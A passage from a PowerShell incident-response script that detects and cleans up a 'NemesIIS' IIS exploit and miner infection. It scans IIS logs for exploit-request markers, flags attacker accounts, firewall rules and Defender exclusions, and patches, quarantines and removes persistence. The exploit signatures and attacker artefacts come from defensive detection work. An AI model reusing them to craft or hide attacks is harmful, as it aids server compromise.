    # linkage pass: scripts that launch/guard a confirmed item (watchdogs, launchers, downloaders)
    $confSet = @{}; foreach ($c in @($ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Confirmed' })) { $confSet[$c.Path.ToLowerInvariant()] = 1 }
    foreach ($c in @($ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Suspicious' -and -not $_.Protected -and $_.Path -match '(?i)\.(bat|cmd|ps1|psm1|vbs|vbe|js|jse|wsf|hta)$' })) {
        $sig = @('STATIC','PERSIST','PROCESS','DEFENDER_EXCL','HISTORY','IOCREF') | Where-Object { $c.Cats.ContainsKey($_) }
        if ($sig.Count -lt 2) { continue }
        $refs = @(); if ($c.Static -and $c.Static.Refs) { $refs += @($c.Static.Refs) }
        foreach ($p in $c.Procs) { $refs += @(Get-PathsFromText ([string]$p.Cmd)) }
        $hit = @($refs | Where-Object { $_ -and $_ -ine $c.Path -and $confSet.ContainsKey($_.ToLowerInvariant()) } | Select-Object -Unique)
        if ($hit.Count) { $c.Verdict = 'Confirmed'; $c.Reason = "script that launches/guards confirmed item(s) $($hit -join ', ') with signals $($sig -join ' + ')" }
    }
    # persistence decisions
    $conf = @{}; foreach ($c in @($ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Confirmed' })) { $conf[$c.Path.ToLowerInvariant()]=$c }
    foreach ($pf in $ctx.Persist) {
        $hitConf = @($pf.Refs | Where-Object { $conf.ContainsKey($_.ToLowerInvariant()) })
        $iocInline = @($pf.Inline | Where-Object { $_ -like 'incident indicator*' })
        if ($hitConf) { $pf.Verdict='Confirmed'; $pf.Reason="launches confirmed item(s): $($hitConf -join ', ')" }
        elseif ($iocInline -and $pf.Inline.Count -ge 2) { $pf.Verdict='Confirmed'; $pf.Reason=($pf.Inline -join '; ') }
        elseif ($pf.Inline.Count -ge 2) { $pf.Verdict='Suspicious'; $pf.Reason=($pf.Inline -join '; ') }
        elseif (@($pf.Refs | Where-Object { $ctx.Cands.ContainsKey($_.ToLowerInvariant()) -and $ctx.Cands[$_.ToLowerInvariant()].Verdict -eq 'Suspicious' })) { $pf.Verdict='Suspicious'; $pf.Reason='launches a suspicious item' }
        elseif ($pf.Inline.Count -eq 1) { $pf.Verdict='Suspicious'; $pf.Reason=$pf.Inline[0] }
    }
    return [pscustomobject]@{ Sweep=$sweep; Recent=$recent }
}

# ---------------- host-level checks ----------------
function Get-IisExploitEvidence($ctx,[string[]]$dirs) {
    $r = [ordered]@{ Attempts=0; Successes=0; FirstSuccess=''; LastSuccess=''; TopIPs=@(); Files=@(); Errors=0 }
    $ips=@{}; $cut=(Get-Date).AddDays(-60)
    Initialize-Fast
    foreach ($d in $dirs) {
        foreach ($f in @(Get-ChildItem -LiteralPath $d -Recurse -File -Filter '*.log' -ErrorAction SilentlyContinue | Where-Object { $_.LastWriteTime -gt $cut })) {
            try {
                $att=0; $suc=0; $first=''; $last=''; $fips=@{}
                if ($script:Fast) {
                    $q = ([WdFast]::IisScan($f.FullName)).Split([char[]]'|')
                    $att=[int]$q[0]; $suc=[int]$q[1]; $first=$q[2]; $last=$q[3]
                    foreach ($kv in ($q[4] -split ';')) { if ($kv) { $z=$kv -split ','; $fips[$z[0]] = [int]$z[1] } }
                } else {
                    $fs = New-Object IO.FileStream($f.FullName,[IO.FileMode]::Open,[IO.FileAccess]::Read,([IO.FileShare]::ReadWrite -bor [IO.FileShare]::Delete))
                    $sr = New-Object IO.StreamReader($fs); $idx=@{}
                    try { while ($null -ne ($line = $sr.ReadLine())) {
                        if ($line.StartsWith('#Fields:')) { $i=0; $idx=@{}; foreach ($n in ($line.Substring(8).Trim() -split ' ')) { $idx[$n]=$i; $i++ }; continue }
                        if ($line.StartsWith('#')) { continue }
                        if ($line.IndexOf('aspnet_webadmin',[StringComparison]::OrdinalIgnoreCase) -lt 0 -and $line.IndexOf('#If+P=0',[StringComparison]::OrdinalIgnoreCase) -lt 0 -and $line.IndexOf('NEMESIIS',[StringComparison]::OrdinalIgnoreCase) -lt 0 -and $line.IndexOf('Sub+R(__ctrl)',[StringComparison]::OrdinalIgnoreCase) -lt 0) { continue }
                        $att++; $p = $line -split ' '
                        $st = $(if ($idx.ContainsKey('sc-status')) { $p[$idx['sc-status']] } else { '' })
                        if ($st -eq '200') { $suc++; $ts = "$($p[0]) $($p[1])Z"; if (-not $first -or $ts -lt $first) { $first=$ts }; if ($ts -gt $last) { $last=$ts }
                            if ($idx.ContainsKey('c-ip')) { $ip=$p[$idx['c-ip']]; $fips[$ip] = 1 + [int]$fips[$ip] } }
                    } } finally { $sr.Close() }
                }
                $r.Attempts += $att; $r.Successes += $suc
                if ($first -and (-not $r.FirstSuccess -or $first -lt $r.FirstSuccess)) { $r.FirstSuccess = $first }
                if ($last -gt $r.LastSuccess) { $r.LastSuccess = $last }
                foreach ($k in @($fips.Keys)) { $ips[$k] = [int]$ips[$k] + [int]$fips[$k] }
                if ($att) { $r.Files += $f.FullName }
            } catch { $r.Errors++ }
        }
    }
    $r.TopIPs = @($ips.GetEnumerator() | Sort-Object Value -Descending | Select-Object -First 15 | ForEach-Object { "$($_.Key) ($($_.Value))" })
    if ($dirs.Count -eq 0) { Add-Coverage 'IIS logs' 'Unavailable' 'no IIS log directory found' }
    elseif ($r.Errors) { Add-Coverage 'IIS logs' 'Partial' "$($r.Errors) log files unreadable" } else { Add-Coverage 'IIS logs' 'OK' "$($dirs -join '; ')" }
    if ($r.Successes) { [void]$ctx.HostEvidence.Add("IIS logs: $($r.Successes) NemesIIS-pattern requests answered HTTP 200 (first $($r.FirstSuccess), last $($r.LastSuccess)); sources: $($r.TopIPs -join ', ')") }
    elseif ($r.Attempts) { [void]$ctx.HostEvidence.Add("IIS logs: $($r.Attempts) NemesIIS-pattern requests, none answered 200") }
    return $r
}
function Get-AccessEvidence($ctx) {
    # report-only: the incident toolkit (nms_stage.exe) can create local accounts and open firewall/WinRM/RDP access.
    # Uses ADSI and the registry (no Get-LocalGroupMember / Get-NetFirewallRule: those can block for minutes).
    try {
        foreach ($gs in 'S-1-5-32-544','S-1-5-32-555') {
            $gname = ((New-Object Security.Principal.SecurityIdentifier($gs)).Translate([Security.Principal.NTAccount]).Value -split '\\')[-1]
            $g = [ADSI]("WinNT://$env:COMPUTERNAME/$gname,group")
            foreach ($m in @($g.psbase.Invoke('Members'))) {
                $mp  = [string]$m.GetType().InvokeMember('ADsPath','GetProperty',$null,$m,$null)
                $cls = [string]$m.GetType().InvokeMember('Class','GetProperty',$null,$m,$null)
                if ($cls -ne 'User' -or $mp -notmatch ('(?i)/' + [regex]::Escape($env:COMPUTERNAME) + '/')) { continue }
                $u = [ADSI]$mp
                $sid = (New-Object Security.Principal.SecurityIdentifier([byte[]]$u.objectSid.Value,0)).Value
                if ($sid -match '-500$') { continue }
                $set = (Get-Date).AddSeconds(-[double]$u.PasswordAge.Value)
                if ($set -ge [datetime]'2026-12-08') { [void]$ctx.HostEvidence.Add("Local account '$($u.Name.Value)' is a member of '$gname' and its password was set about $(Utc $set). The attacker toolkit can create accounts - confirm this account is yours.") }
            }
        }
        Add-Coverage 'Local privileged accounts' 'OK' ''
    } catch { Add-Coverage 'Local privileged accounts' 'Failed' $_.Exception.Message }
    try {
        $fk = 'HKLM:\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\FirewallRules'
        $fp = Get-ItemProperty -LiteralPath $fk -ErrorAction Stop
        foreach ($pp in $fp.PSObject.Properties) { if ($pp.Name -notlike 'PS*' -and ([string]$pp.Value) -match '(?i)\|Name=Nms') { $v=[string]$pp.Value; [void]$ctx.HostEvidence.Add("Firewall rule using the attacker toolkit naming scheme (Nms*): " + $(if ($v.Length -gt 220) { $v.Substring(0,220) } else { $v }) + " - review and remove") } }
        Add-Coverage 'Firewall rules (Nms*)' 'OK' ''
    } catch { Add-Coverage 'Firewall rules (Nms*)' 'Failed' $_.Exception.Message }
}
function Get-Exposure {
    $e = [ordered]@{ OS=''; Build=''; IIS=$false; AspNet45='Unknown'; NetRelease='' }
    try { $o = Get-CimInstance Win32_OperatingSystem; $e.OS=$o.Caption; $e.Build="$($o.BuildNumber).$((Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').UBR)" } catch {}
    $e.IIS = [bool](Get-Service W3SVC -ErrorAction SilentlyContinue)
    try { $ft = Get-WindowsFeature Web-Asp-Net45 -ErrorAction Stop; $e.AspNet45 = [string]$ft.InstallState } catch { $e.AspNet45 = $(if (Test-Path "$env:windir\Microsoft.NET\Framework64\v4.0.30319\aspnet_isapi.dll") {'Present (file check)'} else {'Unknown'}) }
    try { $e.NetRelease = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full' -ErrorAction Stop).Release } catch {}
    return $e
}
function Test-RebootPending {
    $r = @()
    if (Test-Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Component Based Servicing\RebootPending') { $r += 'CBS' }
    if (Test-Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\WindowsUpdate\Auto Update\RebootRequired') { $r += 'WindowsUpdate' }
    try { if ((New-Object -ComObject Microsoft.Update.SystemInfo).RebootRequired) { $r += 'WUA' } } catch {}
    try { if ((Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager' -ErrorAction Stop).PendingFileRenameOperations) { $r += 'PendingFileRename' } } catch {}
    return @($r | Select-Object -Unique)
}

# ---------------- patching ----------------
# KB numbers are only embedded where they were verified for that OS build; other builds use the generic
# "pending security update from the configured source" logic and are reported as such.
$NetKbByBuild = @{ 26100=@('KB5137282'); 20348=@('KB5137284','KB5137287') }
$OsKbByBuild  = @{ 26100=@('KB5143580') }
$NetKBs = @(); if ($NetKbByBuild.ContainsKey($OsBuild)) { $NetKBs = @($NetKbByBuild[$OsBuild]) }
$OsKBs  = @(); if ($OsKbByBuild.ContainsKey($OsBuild))  { $OsKBs  = @($OsKbByBuild[$OsBuild]) }
$PatchTargets = @(
    @{ Id='NET'; KBs=$NetKBs; Label='.NET Framework fix for CVE-2026-142748 (NemesIIS)'; Rx='(?i)\.NET Framework' ; NotRx='' },
    @{ Id='OS';  KBs=$OsKBs;  Label='Windows security (cumulative) update'; Rx='(?i)(Cumulative Update|Security Update|Security Monthly Quality Rollup).*(Windows|Server|\d{5})'; NotRx='(?i)\.NET|Defender|Malicious Software|Security Intelligence' }
)
function Invoke-Patching([bool]$Install) {
    $out = [ordered]@{ Source=''; RebootPendingBefore=(Test-RebootPending); RebootPendingAfter=@(); Targets=@(); Errors=@() }
    $pol='HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate'
    try { $wu=(Get-ItemProperty $pol -ErrorAction Stop).WUServer; $use=(Get-ItemProperty "$pol\AU" -ErrorAction SilentlyContinue).UseWUServer
          $out.Source = $(if ($wu -and $use -eq 1) { "WSUS policy: $wu" } else { 'Windows Update (no active WSUS policy)' }) } catch { $out.Source = 'Windows Update (no WSUS policy)' }
    $hot = @(); try { $hot = @(Get-HotFix -ErrorAction Stop) } catch { $out.Errors += "Get-HotFix: $($_.Exception.Message)" }
    $session=$null; $searcher=$null; $hist=@(); $pending=@(); $searchFailed=$false
    try { $session = New-Object -ComObject Microsoft.Update.Session; $session.ClientApplicationID='Webdade-Miner-Remediation'
          $searcher = $session.CreateUpdateSearcher()   # default ServerSelection = configured source (honours WSUS policy)
          $hc = $searcher.GetTotalHistoryCount(); if ($hc -gt 0) { $hist = @($searcher.QueryHistory(0,[Math]::Min($hc,1000))) } } catch { $out.Errors += "WUA init/history: $($_.Exception.Message)"; $searchFailed=$true }
    if ($searcher) { try { $sr = $searcher.Search("IsInstalled=0 and IsHidden=0 and Type='Software'"); for ($i=0;$i -lt $sr.Updates.Count;$i++) { $pending += $sr.Updates.Item($i) } } catch { $out.Errors += "WUA search: $($_.Exception.Message)"; $searchFailed=$true } }
    foreach ($t in $PatchTargets) {
        $kbs = @($t.KBs); $kbName = $(if ($kbs.Count) { $kbs -join '/' } else { "no KB number embedded for OS build $OsBuild" })
        $r = [ordered]@{ Label=$t.Label; KB=$kbName; Status='Unknown'; Detail=''; Update='' }
        $kbNums = @($kbs | ForEach-Object { $_.Substring(2) })
        $kbRx = $(if ($kbs.Count) { ($kbs -join '|') } else { '^\b$' })
        $hf = $hot | Where-Object { $kbs -contains ([string]$_.HotFixID).ToUpper() } | Select-Object -First 1
        $hh = $hist | Where-Object { $_.Title -match $kbRx -and $_.ResultCode -in 2,3 } | Select-Object -First 1
        $isSec = { param($u) try { for ($j=0;$j -lt $u.Categories.Count;$j++) { if ($u.Categories.Item($j).Name -match 'Security Updates|Critical Updates') { return $true } } } catch {}; return [bool]$u.MsrcSeverity }
        $match = { param($title) ($title -match $t.Rx) -and (-not $t.NotRx -or $title -notmatch $t.NotRx) }
        if ($hf) { $r.Status='Installed'; $r.Detail="Get-HotFix InstalledOn=$($hf.InstalledOn)" }
        elseif ($hh) { $r.Status='Installed'; $r.Detail="update history: $($hh.Title) on $(Utc $hh.Date)" }
        else {
            $cand = @($pending | Where-Object { $ids = @($_.KBArticleIDs); @($kbNums | Where-Object { $ids -contains $_ }).Count -gt 0 })
            $super = $false
            if (-not $cand) { $cand = @($pending | Where-Object { (& $match $_.Title) -and (& $isSec $_) }); if ($cand) { $super=$true } }
            $hsup = $hist | Where-Object { (& $match $_.Title) -and $_.ResultCode -in 2,3 -and $_.Date -ge [datetime]'2026-12-08' } | Select-Object -First 1
            if ($cand) {
                $r.Status = $(if ($super) {'Available (matched by title, not by KB number - confirm it covers ' + $kbName + ')'} else {'Available'})
                $r.Update = ($cand | ForEach-Object { "$($_.Title) [KB$(@($_.KBArticleIDs) -join ',KB')]" }) -join ' | '
                if ($Install) {
                    try {
                        $coll = New-Object -ComObject Microsoft.Update.UpdateColl
                        foreach ($u in $cand) { if (-not $u.EulaAccepted) { $u.AcceptEula() }; [void]$coll.Add($u) }
                        $dl = $session.CreateUpdateDownloader(); $dl.Updates=$coll; $dres = $dl.Download()
                        $ins = $session.CreateUpdateInstaller(); $ins.Updates=$coll; $ires = $ins.Install()
                        $ok=$true; $rb=$false; $det=@()
                        for ($i=0;$i -lt $coll.Count;$i++) { $ur = $ires.GetUpdateResult($i); $det += ("$($coll.Item($i).Title): ResultCode=$($ur.ResultCode) HResult=" + ('0x{0:X8}' -f $ur.HResult) + " Reboot=$($ur.RebootRequired)"); if ($ur.ResultCode -notin 2,3) { $ok=$false }; if ($ur.RebootRequired) { $rb=$true } }
                        $r.Status = $(if (-not $ok) {'Failed'} elseif ($rb -or $ires.RebootRequired) {'Installed - awaiting reboot'} else {'Installed'})
                        if ($super -and $ok) { $r.Status += ' (superseding candidate - confirm)' }
                        $r.Detail = $det -join ' | '
                        Add-Action 'Install update' $kbName $r.Status $r.Detail
                    } catch { $r.Status='Failed'; $r.Detail=$_.Exception.Message; Add-Action 'Install update' $kbName 'FAILED' $r.Detail }
                }
            }
            elseif ($hsup) { $r.Status = 'Installed (possible superseding update - confirm)'; $r.Detail = "$($hsup.Title) on $(Utc $hsup.Date)" }
            elseif ($searchFailed) { $r.Status = 'Unknown - update search failed'; $r.Detail = ($out.Errors -join ' | ') }
            else { $r.Status = 'Unavailable from configured update source'; $r.Detail = $out.Source }
        }
        $out.Targets += [pscustomobject]$r
    }
    $out.RebootPendingAfter = Test-RebootPending
    return $out
}

# ---------------- IIS containment ----------------
$IisSvcFile = Join-Path $env:ProgramData 'Webdade-IR\iis-services-before.json'
function Disable-Iis {
    $svcs = @('W3SVC','WAS') | ForEach-Object { Get-Service -Name $_ -ErrorAction SilentlyContinue } | Where-Object { $_ }
    if (-not $svcs) { Add-Action 'Disable IIS' 'W3SVC/WAS' 'not installed' ''; return }
    if (-not (Test-Path $IisSvcFile)) { @($svcs | ForEach-Object { [ordered]@{Name=$_.Name;StartType=[string]$_.StartType;Status=[string]$_.Status} }) | ConvertTo-Json | Set-Content $IisSvcFile -Encoding UTF8 }
    foreach ($n in 'W3SVC','WAS') {
        if (-not (Get-Service -Name $n -ErrorAction SilentlyContinue)) { continue }
        try { Stop-Service -Name $n -Force -ErrorAction Stop } catch { Add-Action 'Stop service' $n 'FAILED' $_.Exception.Message }
        try { Set-Service -Name $n -StartupType Disabled -ErrorAction Stop; $st=(Get-Service $n).Status; Add-Action 'Disable IIS service' $n $(if ($st -eq 'Stopped') {'OK'} else {"FAILED (status $st)"}) "previous state saved in $IisSvcFile; restore with /enableiis" }
        catch { Add-Action 'Disable IIS service' $n 'FAILED' $_.Exception.Message }
    }
}
function Enable-Iis {
    $prev = @(); if (Test-Path $IisSvcFile) { try { $prev = @((Get-Content $IisSvcFile -Raw | ConvertFrom-Json) | ForEach-Object { $_ }) } catch {} }
    foreach ($n in 'WAS','W3SVC') {
        if (-not (Get-Service -Name $n -ErrorAction SilentlyContinue)) { continue }
        $p = $prev | Where-Object { $_.Name -eq $n } | Select-Object -First 1
        $type = $(if ($p -and $p.StartType -in 'Automatic','Manual') { $p.StartType } else { 'Automatic' })
        try { Set-Service -Name $n -StartupType $type -ErrorAction Stop; if (-not $p -or $p.Status -eq 'Running') { Start-Service -Name $n -ErrorAction Stop }; Write-Host "$n -> $type, $((Get-Service $n).Status)" } catch { Write-Host "$n FAILED: $($_.Exception.Message)" }
    }
}

# ---------------- evidence, quarantine, persistence removal ----------------
function New-RestrictedDir([string]$p) {
    if (-not (Test-Path -LiteralPath $p)) { New-Item -ItemType Directory -Path $p -Force | Out-Null }
    & icacls.exe $p /inheritance:r /grant:r '*S-1-5-32-544:(OI)(CI)F' '*S-1-5-18:(OI)(CI)F' | Out-Null
}
function Export-Evidence($runDir,$ctx,$procs,$conns,$defender) {
    $ev = Join-Path $runDir 'evidence'; New-Item -ItemType Directory -Path $ev -Force | Out-Null
    try { $procs | Export-Csv (Join-Path $ev 'processes.csv') -NoTypeInformation } catch {}
    try { $conns | Export-Csv (Join-Path $ev 'connections.csv') -NoTypeInformation } catch {}
    try { $defender | ConvertTo-Json -Depth 5 | Set-Content (Join-Path $ev 'defender.json') -Encoding UTF8 } catch {}
    try { @($ctx.Persist | ForEach-Object { $_.Entry }) | Select-Object Type,Name,Command,State | Export-Csv (Join-Path $ev 'autostarts.csv') -NoTypeInformation } catch {}
    foreach ($log in 'System','Application','Security','Windows PowerShell','Microsoft-Windows-PowerShell/Operational','Microsoft-Windows-TaskScheduler/Operational','Microsoft-Windows-Windows Defender/Operational','Microsoft-Windows-Sysmon/Operational') {
        $dst = Join-Path $ev (($log -replace '[\\/ ]','_') + '.evtx')
        & cmd.exe /c "wevtutil.exe epl `"$log`" `"$dst`" >nul 2>&1"
        if ($LASTEXITCODE -eq 0) { Add-Action 'Export log' $log 'OK' $dst } else { Add-Action 'Export log' $log 'not exported' "wevtutil exit $LASTEXITCODE (log may not exist)" }
    }
    return $ev
}
function Stop-VerifiedProcess($pinfo,[string]$why) {
    if ($CriticalProcNames -contains ([string]$pinfo.Name).ToLower()) { Add-Action 'Stop process' "PID $($pinfo.Pid) $($pinfo.Name)" 'SKIP-UNSAFE' 'critical system process; manual review'; return }
    $now = Get-CimInstance Win32_Process -Filter "ProcessId=$($pinfo.Pid)" -ErrorAction SilentlyContinue
    if (-not $now) { Add-Action 'Stop process' "PID $($pinfo.Pid) $($pinfo.Name)" 'already exited' $why; return }
    if ("$($now.CreationDate)" -ne "$($pinfo.Created)" -or [string]$now.ExecutablePath -ne [string]$pinfo.Exe -or [string]$now.CommandLine -ne [string]$pinfo.Cmd) {
        Add-Action 'Stop process' "PID $($pinfo.Pid) $($pinfo.Name)" 'SKIP-UNSAFE' 'process identity changed since detection (PID reuse?)'; return }
    try { Stop-Process -Id $pinfo.Pid -Force -ErrorAction Stop; Start-Sleep -Milliseconds 500
          if (Get-Process -Id $pinfo.Pid -ErrorAction SilentlyContinue) { Add-Action 'Stop process' "PID $($pinfo.Pid) $($pinfo.Name)" 'FAILED' 'still running' }
          else { Add-Action 'Stop process' "PID $($pinfo.Pid) $($pinfo.Name)" 'OK' "$why; cmd: $($pinfo.Cmd)" } }
    catch { Add-Action 'Stop process' "PID $($pinfo.Pid) $($pinfo.Name)" 'FAILED' $_.Exception.Message }
}
function Remove-ConfirmedPersistence($pf,[string]$evDir) {
    $e = $pf.Entry; $tag = "$($e.Type) $($e.Name)"
    try {
        switch ($e.Type) {
            'ScheduledTask' {
                $t = Get-ScheduledTask -TaskPath $e.Key.TaskPath -TaskName $e.Key.TaskName -ErrorAction Stop
                $x = Export-ScheduledTask -TaskPath $e.Key.TaskPath -TaskName $e.Key.TaskName; $x | Set-Content (Join-Path $evDir ("task_" + ($e.Key.TaskName -replace '[^\w.-]','_') + '.xml')) -Encoding Unicode
                $all = @($t.Actions | Where-Object { $_.Execute })
                $mine = @($all | Where-Object { $txt = "$($_.Execute) $($_.Arguments)"; (@(Get-PathsFromText $txt) | Where-Object { $pf.Refs -contains $_ }).Count -gt 0 -or (@($IocStrings + $IocDomains | Where-Object { $txt.IndexOf($_,[StringComparison]::OrdinalIgnoreCase) -ge 0 }).Count -gt 0) })
                if ($mine.Count -eq $all.Count) { Unregister-ScheduledTask -TaskPath $e.Key.TaskPath -TaskName $e.Key.TaskName -Confirm:$false -ErrorAction Stop; Add-Action 'Remove scheduled task' $tag 'OK' $pf.Reason }
                else { Disable-ScheduledTask -TaskPath $e.Key.TaskPath -TaskName $e.Key.TaskName -ErrorAction Stop | Out-Null; Add-Action 'Disable scheduled task' $tag 'OK (mixed actions, disabled not deleted - review)' $pf.Reason }
            }
            'Service' {
                & reg.exe export "HKLM\SYSTEM\CurrentControlSet\Services\$($e.Key.Name)" (Join-Path $evDir ("service_" + $e.Key.Name + '.reg')) /y | Out-Null
                $bin = Get-PathsFromText ([string]$e.Command)
                if ($bin | Where-Object { Test-UnderWindows $_ }) { if (-not (@($bin | Where-Object { $pf.Refs -contains $_ -and (-not (Test-UnderWindows $_) -or $script:ConfirmedPaths -contains $_.ToLowerInvariant()) }))) { Add-Action 'Remove service' $tag 'SKIP-UNSAFE' 'service image is a system binary; manual review'; return } }
                Stop-Service -Name $e.Key.Name -Force -ErrorAction SilentlyContinue
                & sc.exe config $e.Key.Name start= disabled | Out-Null
                & sc.exe delete $e.Key.Name | Out-Null
                if ($LASTEXITCODE -eq 0) { Add-Action 'Delete service' $tag 'OK' $pf.Reason } else { Add-Action 'Delete service' $tag 'FAILED' "sc delete exit $LASTEXITCODE (disabled)" }
            }
            'RunKey' {
                $reg = ($e.Key.Path -replace '^Registry::','' -replace '^HKLM:\\','HKLM\' -replace '^HKCU:\\','HKCU\')
                & reg.exe export $reg (Join-Path $evDir ("run_" + ([guid]::NewGuid().ToString('N').Substring(0,8)) + '.reg')) /y | Out-Null
                Remove-ItemProperty -LiteralPath $e.Key.Path -Name $e.Key.Value -ErrorAction Stop; Add-Action 'Remove Run value' $tag 'OK' $pf.Reason
            }
            'StartupFolder' { Add-Action 'Startup item' $tag 'handled by quarantine' 'startup file is quarantined as a confirmed item if confirmed'; }
            'WMI' {
                $c = Get-CimInstance -Namespace root\subscription -ClassName $e.Key.ConsumerClass -Filter ("Name='" + ($e.Key.ConsumerName -replace "'","''") + "'") -ErrorAction Stop
                $b = @(Get-CimInstance -Namespace root\subscription -ClassName __FilterToConsumerBinding | Where-Object { "$($_.Consumer)" -match [regex]::Escape([string]$e.Key.ConsumerName) })
                @{Consumer=$c; Bindings=$b} | Export-Clixml (Join-Path $evDir ("wmi_" + ($e.Key.ConsumerName -replace '[^\w.-]','_') + '.xml'))
                foreach ($x in $b) { $x | Remove-CimInstance -ErrorAction Stop }
                $c | Remove-CimInstance -ErrorAction Stop
                Add-Action 'Remove WMI subscription' $tag 'OK' "$($pf.Reason); bindings removed=$($b.Count); event filters left in place for review"
            }
            default { Add-Action 'Persistence' $tag 'SKIP-UNSAFE' "type $($e.Type) requires manual review" }
        }
    } catch { Add-Action 'Remove persistence' $tag 'FAILED' $_.Exception.Message }
}
function Move-ToQuarantine($c,[string]$qDir) {
    $p = $c.Path
    if (-not (Test-Path -LiteralPath $p)) { Add-Action 'Quarantine' $p 'already absent' ''; return $null }
    if ($c.Protected) { Add-Action 'Quarantine' $p 'SKIP-UNSAFE' 'protected/system file'; return $null }
    try { $now = (Get-FileHash -LiteralPath $p -Algorithm SHA256 -ErrorAction Stop).Hash.ToLowerInvariant() } catch { Add-Action 'Quarantine' $p 'FAILED' "cannot re-hash: $($_.Exception.Message)"; return $null }
    if ($c.Facts.Sha256 -and $now -ne $c.Facts.Sha256) { Add-Action 'Quarantine' $p 'SKIP-UNSAFE' "file changed since detection (was $($c.Facts.Sha256), now $now); re-run /audit"; return $null }
    $dst = Join-Path $qDir ($now + '_' + [IO.Path]::GetFileName($p) + '.quarantine')
    $meta = [ordered]@{ OriginalPath=$p; Sha256=$now; Size=$c.Facts.Size; CreatedUtc=$c.Facts.CreatedUtc; ModifiedUtc=$c.Facts.ModifiedUtc; Signature=$c.Facts.Sig; Reason=$c.Reason; Evidence=@($c.Evidence); QuarantinedUtc=(Get-Date).ToUniversalTime().ToString('s') }
    try {
        if (Test-Path -LiteralPath $dst) { Remove-Item -LiteralPath $p -Force -ErrorAction Stop; Add-Action 'Quarantine' $p 'OK (identical copy already quarantined; original removed)' $dst }
        else { Move-Item -LiteralPath $p -Destination $dst -Force -ErrorAction Stop; & icacls.exe $dst /deny '*S-1-1-0:(X)' | Out-Null; Add-Action 'Quarantine' $p 'OK' "$dst ; $($c.Reason)" }
        $meta | ConvertTo-Json -Depth 4 | Set-Content ($dst + '.json') -Encoding UTF8
        return $meta
    } catch { Add-Action 'Quarantine' $p 'FAILED' $_.Exception.Message; return $null }
}
function Remove-TiedExclusions($defender,$confirmed) {
    if (-not (Get-Command Remove-MpPreference -ErrorAction SilentlyContinue)) { return }
    $done=@{}
    foreach ($c in $confirmed) { foreach ($x in $c.Exclusions) { $k="$($x.Type)|$($x.Value)"; if ($done[$k]) { continue }; $done[$k]=1
        try { if ($x.Type -eq 'Path') { Remove-MpPreference -ExclusionPath $x.Value -ErrorAction Stop } else { Remove-MpPreference -ExclusionProcess $x.Value -ErrorAction Stop }
              Add-Action 'Remove Defender exclusion' "$($x.Type): $($x.Value)" 'OK' "covers confirmed item $($c.Path)" } catch { Add-Action 'Remove Defender exclusion' "$($x.Type): $($x.Value)" 'FAILED' $_.Exception.Message } } }
    foreach ($x in @($defender.ExclusionPath) + @($defender.ExclusionProcess)) {
        if ($IocDefenderExclusions -contains [string]$x) { $type = $(if (@($defender.ExclusionPath) -contains $x) {'Path'} else {'Process'}); $k="$type|$x"; if ($done[$k]) { continue }; $done[$k]=1
            try { if ($type -eq 'Path') { Remove-MpPreference -ExclusionPath $x -ErrorAction Stop } else { Remove-MpPreference -ExclusionProcess $x -ErrorAction Stop }
                  Add-Action 'Remove Defender exclusion' "${type}: $x" 'OK' 'exclusion documented in the incident (added by dl_ps_webclient.bat)' } catch { Add-Action 'Remove Defender exclusion' "${type}: $x" 'FAILED' $_.Exception.Message } }
    }
}

# ---------------- known attacker artefacts and suspect accounts (/apply) ----------------
function Remove-AttackerArtefacts($ctx,[string]$evDir,[string]$qDir) {
    # firewall rules created by the toolkit (Nms*)
    try {
        $fk = 'HKLM:\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\FirewallRules'
        $fp = Get-ItemProperty -LiteralPath $fk -ErrorAction Stop
        $names = @()
        foreach ($pp in $fp.PSObject.Properties) { if ($pp.Name -notlike 'PS*' -and ([string]$pp.Value) -match '(?i)\|Name=(Nms[^|]*)\|') { $names += $matches[1]; Add-Content -LiteralPath (Join-Path $evDir 'firewall_nms_rules.txt') -Value ("$($pp.Name)=$($pp.Value)") -Encoding UTF8 } }
        foreach ($n in @($names | Select-Object -Unique)) {
            & netsh.exe advfirewall firewall delete rule ("name=" + $n) | Out-Null
            if ($LASTEXITCODE -eq 0) { Add-Action 'Delete firewall rule' $n 'OK' 'attacker toolkit naming scheme (Nms*); original saved in evidence\firewall_nms_rules.txt' } else { Add-Action 'Delete firewall rule' $n 'FAILED' "netsh exit $LASTEXITCODE" }
        }
    } catch { Add-Action 'Delete firewall rules (Nms*)' '' 'FAILED' $_.Exception.Message }
    # staging folders
    $stage = @()
    try { foreach ($d in @(Get-ChildItem -LiteralPath $env:ProgramData -Directory -Force -Filter 'DeviceHealth_*' -ErrorAction SilentlyContinue)) { if (Test-Path -LiteralPath (Join-Path $d.FullName 'task.xml')) { $stage += $d.FullName } } } catch {}
    $ecs = Join-Path $env:windir 'Temp\EdgeComponentStaging'; if (Test-Path -LiteralPath $ecs) { $stage += $ecs }
    # scheduled tasks in the attacker's DeviceHealth path (only when they launch something outside Windows / Program Files, or a staging folder exists)
    if (Get-Command Get-ScheduledTask -ErrorAction SilentlyContinue) {
        foreach ($t in @(Get-ScheduledTask -TaskPath '\Microsoft\Windows\DeviceHealth\' -ErrorAction SilentlyContinue)) {
            $tag = "ScheduledTask $($t.TaskPath)$($t.TaskName)"
            try {
                $cmd = (@($t.Actions | Where-Object { $_.Execute } | ForEach-Object { "$($_.Execute) $($_.Arguments)" }) -join ' ; ')
                $outside = @(Get-PathsFromText $cmd | Where-Object { -not (Test-UnderWindows $_) -and -not (Test-UnderProgramFiles $_) })
                if (-not $outside.Count -and -not $stage.Count) { Add-Action 'Remove scheduled task' $tag 'left for review' "no path outside Windows in: $cmd"; continue }
                Export-ScheduledTask -TaskPath $t.TaskPath -TaskName $t.TaskName | Set-Content (Join-Path $evDir ("task_" + ($t.TaskName -replace '[^\w.-]','_') + '.xml')) -Encoding Unicode
